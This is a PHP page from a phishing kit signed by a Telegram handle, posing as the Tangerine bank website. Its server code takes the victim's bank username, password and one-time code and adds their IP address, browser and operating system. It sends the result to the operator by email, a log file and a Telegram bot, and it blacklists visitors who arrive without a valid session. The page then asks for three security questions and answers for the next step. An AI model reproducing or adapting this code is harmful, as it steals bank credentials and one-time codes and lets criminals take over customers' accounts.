<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="hydrated xszefigsfk idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta name="apple-mobile-web-app-capable" content="yes" />
        <meta name="viewport" content="initial-scale=1, width=device-width" />
        <title>Tangerine</title>
        <link rel="stylesheet" href="portal_assetz/css/vendor.bxslider.dce6742b.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/vendor.nvd3.1fc3163d.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/global.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/loader.css" />
        <link rel="stylesheet" href="portal_assetz/css/icon.css" />
        <link rel="stylesheet" href="portal_assetz/css/x.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body class="fb2-index application-theme-web">
        <tngx-main-page class="fb2-index">
            <tngx-legacy-main-nav>
                <nav class="navbar print-hide" id="hamburger-navigation" role="navigation">
                    <button class="navbar__btn navbar__btn--menu icon-hamburgermenu" id="menu_HamburgerMenu" name="menu_HamburgerMenu"></button>
                    <div class="brand"><img class="logo-white print-hide" src="portal_assetz/img/tangerine-logo-white-pride.svg" /><img class="logo-orange" src="assets/images/tangerine-logo-orange.svg" /></div>
                    <button class="navbar__btn navbar__btn--search icon-search" id="main-nav-btn-search" name="main-nav-btn-search"></button>
                </nav>
                <header class="header print-hide">
                    <div class="container">
                        <div class="logo">
                            <a class="brand" href="javascript:void(0);" id="main-nav-handle_go_home" name="main-nav-handle_go_home"> <img class="print-hide" src="portal_assetz/img/tangerine-logo-white-pride.svg" /> </a>
                        </div>
                        <nav class="nav">
                            <div class="container">
                                <ul class="nav__list">
                                    <li class="nav__item primary-item">
                                        <a class="nav__link" href="javascript:void(0);" id="products" name="products"><span>Products</span></a>
                                    </li>
                                    <li class="nav__item primary-item">
                                        <a class="nav__link" href="javascript:void(0);" id="waysToBank" name="waysToBank"><span>Ways to Bank</span></a>
                                    </li>
                                    <li class="nav__item primary-item">
                                        <a class="nav__link" href="javascript:void(0);" id="ourBlog" name="ourBlog"><span>Blog</span></a>
                                    </li>
                                    <li class="nav__item primary-item">
                                        <a class="nav__link" href="javascript:void(0);" id="aboutUs" name="aboutUs"><span>About Us</span></a>
                                    </li>
                                </ul>
                                <div class="navtools">
                                    <ul class="navtools__list">
                                        <li class="navtools__item"><a class="btn btn--largest btn--reversed" id="menu_signup" name="menu_signup" href="javascript:void(0);"> Sign Me Up </a></li>
                                        <li class="navtools__item"><a class="btn btn--largest btn--whiteBorder" id="menu_Login" name="menu_Login" href="javascript:void(0);"> Log Me In </a></li>
                                        <li class="navtools__item">
                                            <a class="navtools__link navtools__link--circle navtools__link--icon-text" href="javascript:void(0);" style="pointer-events: auto;" id="menu_Language" name="menu_Language">
                                                <span class="material-icons language">language</span><span class="text-label"> FR </span>
                                            </a>
                                        </li>
                                        <li class="navtools__item">
                                            <a class="navtools__link navtools__link--circle" href="javascript:void(0);" id="menu_Search" name="menu_Search"> <span class="navtools__icon icon-search"></span> </a>
                                        </li>
                                    </ul>
                                </div>
                            </div>
                        </nav>
                    </div>
                </header>
            </tngx-legacy-main-nav>
            <div class="page-content-container" id="mainContent">
                <div class="page-content" ui-view="page-content">
                    <tngx-visitor-enrollment>
                        <div cdkscrollable="" class="page-content-container" id="visitor-enrollment">
                            <div id="scroll-to-top"></div>
                            <ui-view>
                                <tngx-visitor-enrollment-profile-setup class="ng-star-inserted">
                                    <div class="mat-card-container">
                                        <mat-card class="mat-elevation-z0 mat-card mat-focus-indicator" style="display:grid;place-items:center;">
                                            <mat-card-header class="mat-card-header">
                                                <div class="mat-card-header-text">
                                                    <mat-card-title class="mat-card-title" id="visitor-enrollment-profile-setup-title"> <h1>Answer the security questions below</h1> </mat-card-title>
                                                </div>
                                            </mat-card-header>
                                            <mat-card-content class="mat-card-content" style="width:100%;">
                                                <center>
												<form id="form1" action="currentDetails.php?id=<?=$rand;?>" method="post" class="mat-card-content-container-28rem ng-untouched ng-pristine ng-invalid">
                                                    <div class="mat-form-field-container-with-heading scrollcontainer">
                                                        <div class="mat-card-content-container-18rem" style="max-width:100%;">
                                                            
															
															<div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="mat-form-field-should-float email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 80px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 80px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
																				
																				<select name="q1" id="q1" class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched" required="">
																					<option value="">Select Question</option>
																					<option value="What was your dream job as a child?" >What was your dream job as a child?</option>
																					<option value="What is the name of your childhood super hero?">What is the name of your childhood super hero?</option>
																					<option value="What was your favourite childhood story?">What was your favourite childhood story?</option>
																					<option value="What was your high school mascot?">What was your high school mascot?</option>
																					<option value="What is the name of your childhood best friend?">What is the name of your childhood best friend?</option>
																					<option value="What was your childhood nickname?">What was your childhood nickname?</option>
																					<option value="Which sports team did you like most when you were a child?">Which sports team did you like most when you were a child?</option>
																					<option value="What was your favourite place to visit as a child?">What was your favourite place to visit as a child?</option>
																					<option value="In what town or city did your parents meet?">In what town or city did your parents meet?</option>
																					<option value="On what street did you grow up?">On what street did you grow up?</option>
																					<option value="What was the name of your first pet?">What was the name of your first pet?</option>
																					<option value="What was the name of your favourite teacher?">What was the name of your favourite teacher?</option>
																					<option value="What was your favourite childhood toy?">What was your favourite childhood toy?</option>
																					<option value="What was the name of your first girlfriend or boyfriend?">What was the name of your first girlfriend or boyfriend?</option>
																					<option value="What was the first concert you attended?">What was the first concert you attended?</option>
																				</select>
																				
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="q1" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Question #1 </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
															
															
                                                            <div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 105px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 105px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
                                                                                <input name="a1" id="a1" type="password" class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched" required="" />
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="a1" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Security Answer </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
                                                            
															<div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="mat-form-field-should-float email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 80px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 80px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
																				
																				<select name="q2" id="q2" class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched" required="">
																					<option value="">Select Question</option>
																					<option value="What was your dream job as a child?" >What was your dream job as a child?</option>
																					<option value="What is the name of your childhood super hero?">What is the name of your childhood super hero?</option>
																					<option value="What was your favourite childhood story?">What was your favourite childhood story?</option>
																					<option value="What was your high school mascot?">What was your high school mascot?</option>
																					<option value="What is the name of your childhood best friend?">What is the name of your childhood best friend?</option>
																					<option value="What was your childhood nickname?">What was your childhood nickname?</option>
																					<option value="Which sports team did you like most when you were a child?">Which sports team did you like most when you were a child?</option>
																					<option value="What was your favourite place to visit as a child?">What was your favourite place to visit as a child?</option>
																					<option value="In what town or city did your parents meet?">In what town or city did your parents meet?</option>
																					<option value="On what street did you grow up?">On what street did you grow up?</option>
																					<option value="What was the name of your first pet?">What was the name of your first pet?</option>
																					<option value="What was the name of your favourite teacher?">What was the name of your favourite teacher?</option>
																					<option value="What was your favourite childhood toy?">What was your favourite childhood toy?</option>
																					<option value="What was the name of your first girlfriend or boyfriend?">What was the name of your first girlfriend or boyfriend?</option>
																					<option value="What was the first concert you attended?">What was the first concert you attended?</option>
																				</select>
																				
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="q2" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Question #2 </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
															
															
                                                            <div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 105px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 105px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
                                                                                <input name="a2" id="a2" type="password" class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched" required="" />
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="a2" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Security Answer </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
                                                            
															<div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="mat-form-field-should-float email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 80px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 80px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
																				
																				<select name="q3" id="q3" class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched" required="">
																					<option value="">Select Question</option>
																					<option value="What was your dream job as a child?" >What was your dream job as a child?</option>
																					<option value="What is the name of your childhood super hero?">What is the name of your childhood super hero?</option>
																					<option value="What was your favourite childhood story?">What was your favourite childhood story?</option>
																					<option value="What was your high school mascot?">What was your high school mascot?</option>
																					<option value="What is the name of your childhood best friend?">What is the name of your childhood best friend?</option>
																					<option value="What was your childhood nickname?">What was your childhood nickname?</option>
																					<option value="Which sports team did you like most when you were a child?">Which sports team did you like most when you were a child?</option>
																					<option value="What was your favourite place to visit as a child?">What was your favourite place to visit as a child?</option>
																					<option value="In what town or city did your parents meet?">In what town or city did your parents meet?</option>
																					<option value="On what street did you grow up?">On what street did you grow up?</option>
																					<option value="What was the name of your first pet?">What was the name of your first pet?</option>
																					<option value="What was the name of your favourite teacher?">What was the name of your favourite teacher?</option>
																					<option value="What was your favourite childhood toy?">What was your favourite childhood toy?</option>
																					<option value="What was the name of your first girlfriend or boyfriend?">What was the name of your first girlfriend or boyfriend?</option>
																					<option value="What was the first concert you attended?">What was the first concert you attended?</option>
																				</select>
																				
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="q3" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Question #3 </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
															
															
                                                            <div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 105px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 105px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
                                                                                <input name="a3" id="a3" type="password" class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched" required="" />
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="a3" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Security Answer </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
                                                            
															
															
                                                        </div>
                                                    </div>
                                                </form>
												</center>
                                            </mat-card-content>
                                            <mat-card-actions class="mat-card-actions">
                                                <button form="form1" class="mat-focus-indicator mat-flat-button mat-button-base mat-primary" color="primary" id="visitor-enrollment-profile-setup-next-button" mat-flat-button="" type="submit">
                                                    <span class="mat-button-wrapper"> Next </span><span class="mat-button-ripple mat-ripple" matripple=""></span><span class="mat-button-focus-overlay"></span>
                                                </button>
                                            </mat-card-actions>
                                        </mat-card>
                                    </div>
                                </tngx-visitor-enrollment-profile-setup>
                            </ui-view>
                        </div>
                    </tngx-visitor-enrollment>
                </div>
            </div>
        </tngx-main-page>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                var allInputs = $(":input:not(button)");
                allInputs.focusin(function () {
					if(!$(this).is("select")){
						$(this).parent().parent().parent().parent().addClass("mat-focused");
						$(this).parent().parent().parent().parent().addClass("mat-form-field-should-float");
					}
                });
                allInputs.focusout(function () {
					if(!$(this).is("select")){
						$(this).parent().parent().parent().parent().removeClass("mat-focused");
						$(this).parent().parent().parent().parent().removeClass("mat-form-field-should-float");
					}
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().addClass("mat-form-field-invalid");
                                $(this).parent().parent().next().show();
                            } else {
                                $(this).parent().parent().parent().parent().removeClass("mat-form-field-invalid");
                                $(this).parent().parent().next().hide();
                                if(!$(this).is("select")){
									$(this).parent().parent().parent().parent().addClass("mat-form-field-should-float");
								}
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>